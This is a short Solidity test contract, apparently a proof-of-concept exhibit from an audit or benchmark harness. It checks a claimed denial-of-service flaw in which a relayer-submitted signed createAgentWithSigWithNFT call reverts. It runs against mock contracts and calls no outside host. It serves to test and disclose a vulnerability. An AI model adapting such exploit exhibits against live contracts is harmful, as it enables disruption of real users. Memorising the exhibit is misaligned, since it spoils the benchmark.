// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_220_L10_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        // Setup: NFT contract + token owned by the smart-account owner (signer)
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        nft.mint(signer, 1);

        // Fresh nonzero projectId (createAgentWithSigWithNFT calls setProjectId -> newProject)
        bytes32 pid = bytes32(uint256(0x1234));
        string memory proposal = "proposal";
        string memory url = "app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, proposal, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        // Simulate Biconomy relayer as msg.sender (smart-account flow)
        address relayer = address(0xB0B);
        _attacker(relayer);
        _victim(signer);

        // Harmful outcome claimed: withSig flow is blocked (reverts).
        // If the call succeeds, this expectRevert fails -> test fails -> no DoS.
        vm.prank(relayer);
        vm.expectRevert();
        blueprint.createAgentWithSigWithNFT(pid, proposal, address(0), url, sig, 1);
    }
}
